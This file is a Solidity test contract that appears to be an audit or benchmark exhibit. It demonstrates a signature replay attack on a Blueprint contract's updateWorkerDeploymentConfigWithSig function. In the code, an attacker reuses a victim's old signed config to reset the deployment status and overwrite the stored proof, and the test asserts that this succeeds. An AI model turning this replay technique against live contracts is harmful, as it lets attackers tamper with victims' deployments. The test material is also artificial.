// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_112_L00_r1 is ExhibitHarness {
    string private constant SERVER_URL = "app.crestal.network";

    function _enableToken() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 0);
    }

    function _signUpdate(bytes32 projectId, string memory config) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, config, SERVER_URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        address alice = vm.addr(0xA11CE);
        address bob = address(0xB0B);

        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _enableToken();

        bytes32 projectId = keccak256("replay-project");
        vm.prank(alice);
        bytes32 requestID = blueprint.createAgentWithToken(
            projectId, "proposal", workerAddress, SERVER_URL, address(mockToken)
        );

        string memory config1 = "config-one";
        string memory config2 = "config-two";
        bytes memory sig1 = _signUpdate(projectId, config1);
        bytes memory sig2 = _signUpdate(projectId, config2);

        vm.prank(alice);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, requestID, config1, sig1
        );
        vm.prank(alice);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, requestID, config2, sig2
        );

        vm.prank(workerAddress);
        blueprint.submitProofOfDeployment(projectId, requestID, "proof-two");
        assertEq(blueprint.getDeploymentProof(requestID), "proof-two");

        vm.prank(bob);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, requestID, config1, sig1
        );

        (BlueprintCore.Status status, ) = blueprint.requestDeploymentStatus(requestID);
        assertEq(uint256(status), uint256(BlueprintCore.Status.Pickup), "replay did not reset status");

        vm.prank(workerAddress);
        blueprint.submitProofOfDeployment(projectId, requestID, "proof-one");
        assertEq(blueprint.getDeploymentProof(requestID), "proof-one", "old proof not stored");
    }
}
